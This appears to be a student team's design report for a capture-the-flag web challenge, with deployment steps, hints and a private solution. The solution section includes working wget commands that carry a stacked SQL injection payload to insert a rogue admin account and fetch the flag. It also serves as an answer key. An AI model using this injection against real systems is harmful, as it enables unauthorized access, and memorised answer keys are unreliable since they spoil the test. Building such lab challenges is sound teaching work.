# team-05 c1 creation report

Members: Lukke, Che, Majd

## c1. Walking Experience

### Player description
Walking Experience delivers a publicly accessible service, did they do their due dilligence in protecting their systems? See if you can get into their admin portal. The CVD specifies, you can add and read any data you want. However, you are not allowed to alter or remove data.

### Design and difficulty (private)

Complex targetting 20minutes. 
Three stages connect service discovery, admin login endpoint discovery and missing sql sanitization on user name. The web service runs on a port players must discover. The HTTP server on port 6546 must be discovered, the HTTP endpoint /api/admin/login must be guessed based on the common naming conventions. The user name on that page allows SQL injection, the table names and column names all follow very basic naming and can be easily guessed. The player must insert a new admin account to get into an admin session, to steal the flag. Each solver can log in independently, although they could theoretically overwrite each others admin usernames and passwords, this is won't occur if they just insert new custom usernames.

### Deployment instructions

Use the files in `project/`: `compose.yml` defines the service and port mapping, `Dockerfile` builds the images, and `flag.txt` contains the challenge flag. From the project directory on the VM:

`cp .env.example .env`
`sed -i 's|^ADMIN_SESSION_SECRET=.*|ADMIN_SESSION_SECRET=af96b127008ea86af123992730bfdc37267ce1d8d|' .env`
`docker compose up -d --build`

This creates the database and loads the initial routes automatically. The first build may take a few minutes. No database setup is needed.
`cp flag.txt CTF_gr5_EthicalHacking/server/`

Complete project: `project/`.

### Services accessible to solvers (private)

Declared VM IP: 10.10.0.101.

- ctf_gr5_ethicalhacking-app-1: VM port 6546/tcp. Walking Experience Website with route details and hidden admin portal.

### Solution and expected evidence

1. From the solver VM, run `nmap -sV -p- <c1-ip>` against the assigned challenge VM. Inspect the discovered HTTP service with `curl` or forward that port through your own VM to a browser on your computer. TCP 6546 serves the Walking Experience Website. The public challenge description does not disclose this port.
2. In the Javascript code loaded by the main page, find the #admin anchor and /api/admin/login. The webpage loads a different page if suffixed by `#admin` and a post request to `/api/admin/login/` returns an unauthorized error.
3. Use SQL Injection in the username field on the login form on /api/admin/login to add a new admin user.
The table has 3 of the most obvious aliases: users, admins, admin and the column names are called after the form names: username and password.
`wget <c1-ip>:6546/api/admin/login --header=\"Content-Type: application/json\" --post-data=$'{\"username\": \"NA\'; insert into admin_users (username, password_hash) values (\'admin_group5\', \'allyourbasearebelongtous\'); select * from admin_users where username = \'NA\", \"password\": \"\"}'` 
`wget <c1-ip>:6546/api/admin/login --header=\"Content-Type: application/json\" --post-data=$'{\"username\": \"admin_group5\", \"password\": \"allyourbasearebelongtous\"}' --save-cookies=cookies.txt --keep-session-cookies`
followed by a `wget <c1-ip>:6546/api/flag --load-cookies=cookies.txt` returns the flag (the <c1-ip>:6546/#admin page also has a button to this url).

Private answer-key flag: `project/flag.txt`.

### Hints

- Step 1: Which service is listening on the target VM?
- Step 2: Is there anything interesting to find in the javascript code?
- Step 3: How does the returned data and return code change if you try different types of input in the username form?

Files provided to players with the challenge description (optional): `files/`. All project files remain private.
